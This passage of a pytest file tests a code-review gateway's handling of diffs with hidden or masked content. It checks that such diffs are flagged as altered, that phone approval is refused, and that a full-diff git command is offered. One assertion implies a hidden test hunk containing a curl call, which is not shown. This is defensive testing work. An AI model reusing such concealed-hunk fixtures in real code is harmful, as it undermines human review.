    assert approve(db, cfg, head, "terminal", T0 + 2, listed_only=False)["commit"] == head
    assert copy_files(current(db, cfg)) == (*COPY_FILES, "heartbeat_wake.py")

def test_a_file_the_record_lacks_that_changed_since_is_one_diff_from_nothing(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir)
    approved_before_heartbeat_wake_joined(db, cfg, commit)
    head = commit_file(cfg.conductor_dir, "heartbeat_wake.py", WAKE + "INTERVAL = 900\n", "the wake's interval")
    since = gitrepo.diff(cfg.conductor_dir, commit, head, (WAKE_PATH,)).text  # what the commits since show of it
    assert "@@ -1,2 +1,3 @@" in since and "+INTERVAL = 900\n" in since and "+def unready" not in since
    review = router_status(db, cfg)
    wake = files_of(review)[WAKE_PATH]
    assert [entry["commit"] for entry in review["commits"]] == [head] and wake["approved_sha256"] is None
    assert wake["diff"].endswith(as_added(WAKE + "INTERVAL = 900\n")) and "new file mode 100644\n" in wake["diff"]
    assert wake["diff"].count("@@") == 2 and wake["diff_altered"] is False  # one hunk, of the head's whole file
    assert approve(db, cfg, head, BY_DEVICE, T0 + 1, listed_only=True)["commit"] == head

def test_a_change_far_from_the_hidden_part_of_a_file_the_record_lacks_is_still_judged_whole(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir, HIDDEN_HUNK + FILLER + "X = 1\n")
    approved_before_heartbeat_wake_joined(db, cfg, commit)
    head = commit_file(cfg.conductor_dir, "heartbeat_wake.py", HIDDEN_HUNK + FILLER + "X = 2\n", "the wake's X")
    since = gitrepo.diff(cfg.conductor_dir, commit, head, (WAKE_PATH,))  # the commits' diff: the last lines alone
    assert "-X = 1\n+X = 2\n" in since.text and since.altered is False
    wake = files_of(router_status(db, cfg))[WAKE_PATH]
    assert "+X = 2\n" in wake["diff"] and "X = 1" not in wake["diff"] and "+line_0 = 0\n" in wake["diff"]
    assert wake["diff_altered"] is True and "curl" not in wake["diff"]
    with pytest.raises(GatewayError) as e:
        approve(db, cfg, head, BY_DEVICE, T0 + 1, listed_only=True)
    assert e.value.code == "review_altered" and current(db, cfg).commit == commit

def test_a_record_that_holds_the_file_reviews_it_from_the_approved_commit(tmp_path, store):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir, HIDDEN_HUNK + FILLER + "X = 1\n")
    approve(db, cfg, commit, "terminal", T0, listed_only=False)  # the terminal's, which the hidden part needs
    assert files_of(router_status(db, cfg))[WAKE_PATH]["diff"] == ""
    head = commit_file(cfg.conductor_dir, "heartbeat_wake.py", HIDDEN_HUNK + FILLER + "X = 2\n", "the wake's X")
    wake = files_of(router_status(db, cfg))[WAKE_PATH]
    assert wake["approved_sha256"] == current(db, cfg).sha256["heartbeat_wake.py"] != wake["head_sha256"]
    assert wake["diff"] == gitrepo.diff(cfg.conductor_dir, commit, head, (WAKE_PATH,)).text
    assert "-X = 1\n+X = 2\n" in wake["diff"] and "new file mode" not in wake["diff"] and "+line_0" not in wake["diff"]
    assert wake["diff_altered"] is False  # the hidden part is the copy's already, and no part of this review
    assert approve(db, cfg, head, BY_DEVICE, T0 + 1, listed_only=True)["commit"] == head

def test_approve_router_names_the_command_that_shows_a_file_the_record_lacks_whole(tmp_path, store, monkeypatch,
                                                                                   capsys):
    db, cfg, a, b = setup(tmp_path, store)
    commit = with_heartbeat_wake(cfg.conductor_dir, WAKE + HIDDEN_HUNK)
    approved_before_heartbeat_wake_joined(db, cfg, commit)
    c = commit_file(cfg.conductor_dir, "discord_qna.py", HIDDEN_HUNK, "a hidden hunk")
    empty = git(cfg.conductor_dir, "hash-object", "-t", "tree", "/dev/null")
    monkeypatch.setattr(builtins, "input", lambda prompt: "n")
    assert main(["--env", "prod", "--state-dir", str(tmp_path), "approve-router"]) == 1
    out = capsys.readouterr().out.splitlines()
    warning = ("Warning: the diff of {path} holds masked or invisible content, which the phone cannot approve: read "
               f"it whole with git -C {cfg.conductor_dir} diff --no-ext-diff --no-textconv {{since}} {c} -- {{path}}")
    assert out[-6:] == ["Files changed: 2", "  director/discord_qna.py", f"  {WAKE_PATH}",
                        warning.format(path="director/discord_qna.py", since=commit),
                        warning.format(path=WAKE_PATH, since=empty), lacking_warning(c, "R1", "R2")]
    # and the command shows the file whole, though no commit since the approved one changed it
    shown = git(cfg.conductor_dir, "diff", "--no-ext-diff", "--no-textconv", empty, c, "--", WAKE_PATH)
    assert shown.endswith(as_added(WAKE + HIDDEN_HUNK).rstrip("\n"))
